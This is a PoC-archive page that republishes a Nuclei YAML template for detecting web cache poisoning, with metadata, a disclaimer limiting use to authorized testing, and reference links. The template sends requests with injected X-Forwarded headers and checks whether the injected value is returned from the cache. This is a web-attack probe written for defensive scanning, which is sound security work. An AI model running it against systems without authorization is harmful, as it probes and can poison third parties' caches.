---
title: 'cache-poisoning: Cache Poisoning Detection'
cve: ''
severity: 低危
type: ''
vendor: ''
product: cache poisoning
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/cache-poisoning.yaml
biupoc_url: https://poc.biu.life/ti/6z7arVplmESPtHgzhmkmEhdf9VcD0bnJhy7d3Pw5CNZrKnnwsAihZ85CiZqnZIwmabcsBhLLsPYJ
references:
- https://portswigger.net/web-security/web-cache-poisoning
- https://owasp.org/www-community/attacks/Cache_Poisoning
- https://www.imperva.com/learn/application-security/cache-poisoning/
- https://www.tenable.com/blog/identifying-web-cache-poisoning-and-web-cache-deception-how-tenable-web-app-scanning-can-help
- https://www.cloudflare.com/learning/dns/dns-cache-poisoning/
- https://dl.acm.org/doi/10.1145/3658644.3690361
- https://pentest-tools.com/blog/web-cache-poisoning
- https://portswigger.net/web-security/web-cache-deception
- https://www.akamai.com/glossary/what-is-dns-cache-poisoning
- https://www.first.org/global/sigs/dns/stakeholder-advice/detection/cache-poisoning
---

# cache-poisoning: Cache Poisoning Detection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6z7arVplmESPtHgzhmkmEhdf9VcD0bnJhy7d3Pw5CNZrKnnwsAihZ85CiZqnZIwmabcsBhLLsPYJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：cache poisoning
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

This template detects Cache poisoning.

## PoC

```yaml
id: cache-poisoning

info:
  name: Cache Poisoning Detection
  author: melbadry9,xelkomy,akincibor,dogasantos
  severity: low
  description: This template detects Cache poisoning.
  reference:
    - https://web.archive.org/web/20210422000653/https://blog.melbadry9.xyz/fuzzing/nuclei-cache-poisoning
    - https://portswigger.net/research/practical-web-cache-poisoning
    - https://portswigger.net/web-security/web-cache-poisoning
  metadata:
    max-request: 2
  tags: cache,generic,vuln
variables:
  cache_key: "{{to_lower(rand_base(6))}}"
  cache_header: "{{to_lower(rand_base(6))}}"

http:
  - raw:
      - |
        GET /?{{cache_key}}=9 HTTP/1.1
        Host: {{Hostname}}
        X-Forwarded-Prefix: {{cache_header}}.xfp
        X-Forwarded-Host: {{cache_header}}.xfh
        X-Forwarded-For: {{cache_header}}.xff
      - |
        GET /?{{cache_key}}=9 HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains(body_2, cache_header)'
# digest: 490a004630440220195871a98dcf91cf712d63e6b71a15236fa3b8e5ff457d23707058e8416c3af702200874a793ee3666f4273dcc650841fe825c0e7522d4259d61f27413aabeb09fa8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cache-poisoning-cache-poisoning-detection.yaml`](../../pocs/2025/2025_cache-poisoning-cache-poisoning-detection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/cache-poisoning.yaml
- https://portswigger.net/web-security/web-cache-poisoning
- https://owasp.org/www-community/attacks/Cache_Poisoning
- https://www.imperva.com/learn/application-security/cache-poisoning/
- https://www.tenable.com/blog/identifying-web-cache-poisoning-and-web-cache-deception-how-tenable-web-app-scanning-can-help
- https://www.cloudflare.com/learning/dns/dns-cache-poisoning/
- https://dl.acm.org/doi/10.1145/3658644.3690361
- https://pentest-tools.com/blog/web-cache-poisoning
- https://portswigger.net/web-security/web-cache-deception
- https://www.akamai.com/glossary/what-is-dns-cache-poisoning
- https://www.first.org/global/sigs/dns/stakeholder-advice/detection/cache-poisoning
